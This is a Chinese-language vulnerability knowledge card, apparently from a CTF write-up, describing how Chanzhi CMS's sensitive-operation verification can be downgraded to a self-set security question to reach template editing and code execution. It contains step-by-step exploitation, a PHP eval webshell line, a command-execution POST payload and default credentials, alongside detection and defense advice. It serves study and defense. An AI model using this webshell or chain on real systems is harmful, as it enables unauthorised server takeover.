---
id: web-php-framework-chanzhi-important-operation-verification-switch-template-rce
title: 蝉知 CMS 重要操作验证方式降级绕过：切换为自设密保问题验证后编辑模板 Getshell
type: scenario
domain: web
path: web/php/framework
technique: chanzhi-important-operation-verification-downgrade-template-rce
tags:
- php
- cms
- chanzhi
- auth-bypass
- security-question
- template
- rce
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V898
  verified_at: '2026-11-17T10:07:54+08:00'
  notes: 已对照原文与 18 张截图核对：图14 编辑模板被 fdbe.txt 拦截、图15 安全设置中重要操作可选文件/邮件/密保三种验证、图16 设置密保问题、图17 添加用户时选密保问题验证并填 whoami 激活、图12 模板保存成功、图13 命令回显 flag 均一致。原 affected_versions 蝉知 7.7 为页面环境版本而非受影响区间，已按 brief clear。dedup 判 new，唯一 related 为密码重置流程的密保绕过卡，机制不同。未验证点：未复现。
url: /docs/web/php/framework/web-php-framework-chanzhi-important-operation-verification-switch-template-rce/
draft: false
kb_aliases:
- 蝉知 密保问题验证
- 重要操作验证切换
- 蝉知 非预期解
- 蝉知 模板编辑绕过
- 密保问题二次验证绕过
---

## 一句话结论

蝉知 CMS 把「重要操作」的二次验证方式做成后台可勾选配置（文件验证 / 邮件验证码验证 / 密保问题验证），而密保问题与答案可由用户在个人主页自行设置；攻击者取得任意后台账号后，把验证方式切换为「密保问题验证」，再借一次密保验证的敏感操作（如添加管理员）激活会话授权，即可绕过 fdbe.txt 文件验证直接编辑模板写入 PHP 木马 Getshell。

## 原理

- **受限点与预期解**：后台「编辑模板」等敏感操作要求先通过「重要操作」验证；原文环境的配置是「文件验证」（需服务器存在指定文件 `/var/www/html/system/tmp/fdbe.txt`），无法直接满足。
- **验证方式可配置**：「设置 → 安全 → 安全设置」中「重要操作」提供三个可勾选项：文件验证、邮件验证码验证、密保问题验证。勾选哪个即使用哪个作为敏感操作放行条件——该配置属于后台功能，当前会话可修改。
- **密保问题自设**：个人主页可设置自己的密保问题（如「我是谁」）与答案（如 `whoami`），完全由账号本人控制；答案不存在强度要求，也不是服务端保管的秘密。
- **激活与放行**：把重要操作验证切换为「密保问题验证」后，在「设置 → 管理员 → 添加用户」等需要重要操作权限的动作中，系统弹出密保问题验证，答对后当前会话被标记为「已通过重要操作验证」；此后编辑模板不再要求 fdbe.txt，模板保存成功。
- **本质**：配置/业务逻辑缺陷——二次验证方式可以被攻击者降级为自己完全掌握的弱验证（自设密保），文件验证这一本来与服务器状态绑定的门槛被绕过；与代码注入无关，但直接导致模板编辑 RCE。
- **放大器**：默认 `demo/demo` 用户同样具有上述后台功能，若管理员未禁用该默认账号，任何知道 demo 口令的人都能完成全链。

## 触发条件

- 蝉知 CMS（原文 7.7），可登录后台（弱口令 admin/12345、默认 demo/demo 或其它方式取得会话）。
- 当前账号可访问「设置 → 安全」并修改「重要操作」验证方式，且可在个人主页设置密保问题。
- 系统存在一处会触发重要操作验证的功能（如添加管理员）供激活验证状态。
- 模板目录可写。

## 利用步骤

1. 登录后台，确认「编辑模板」被文件验证弹窗（fdbe.txt）拦截。
2. 进入「设置 → 安全 → 安全设置」，在「重要操作」勾选「密保问题验证」（可保留其余项），保存。
3. 进入个人主页设置密保问题（问题与答案任意，如「我是谁 / whoami」），保存。
4. 进入「设置 → 管理员 → 添加用户」（或其它敏感操作），验证方式选「密保问题验证」，填写第 3 步设置的答案，提交；此操作激活了当前会话的重要操作授权。
5. 返回「设计 → 编辑模板」，在模板（如 `system/tmp/template/default/common/header.html.php`）末尾插入 `<?php eval($_POST['whoami']);?>`，保存成功。
6. 访问站点首页，POST `whoami=system("cat /flag");` 执行命令获取结果。

## PoC

操作序列（后台 UI）：

```text
设置 → 安全 → 安全设置 → 重要操作：勾选「密保问题验证」→ 保存
个人主页 → 设置密保问题：问题「我是谁」 答案「whoami」→ 保存
设置 → 管理员 → 添加用户 → 验证方式「密保问题验证」→ 答案 whoami → 保存
设计 → 编辑模板 → 模板末尾插入 <?php eval($_POST['whoami']);?> → 保存（不再弹 fdbe.txt 提示）
```

利用请求：

```http
POST / HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

whoami=system("cat /flag");
```

## 变体与关联

- 与同文章的目录穿越链对比：预期解用微信二维码上传穿越创建 fdbe.txt（目录）绕过文件验证，见 [[web-php-framework-chanzhi-wechat-qrcode-traversal-file-validation-bypass-template-rce]]；本卡是配置层绕过，两条路径最终都落到「编辑模板写入 PHP 代码」。
- 泛化思路：任何「二次验证方式可由用户配置/自选」的后台（密保问题、弱口令提示、可关闭的邮件验证码等）都可能被降级绕过；发现敏感操作验证时优先检查验证方式是否可切换。
- 默认账号 demo/demo 可复现全链，默认账号禁用是实际防护的重要一环。

## 检测与防御

- 检测：后台安全设置中重要操作验证方式被切换为密保问题；短时间内出现「修改安全设置 + 设置密保 + 添加管理员 + 编辑模板」的连续操作；模板文件出现 `eval`/`$_POST` 等代码特征。
- 防御：重要操作验证方式应由服务端策略固定（如强制文件/多因素验证），不允许后台会话自行降低验证强度；密保问题不应用于敏感授权，或至少要求与原密码/多因素联合校验；模板编辑加签名校验与只读挂载；删除默认 demo 用户，后台强口令与操作审计。
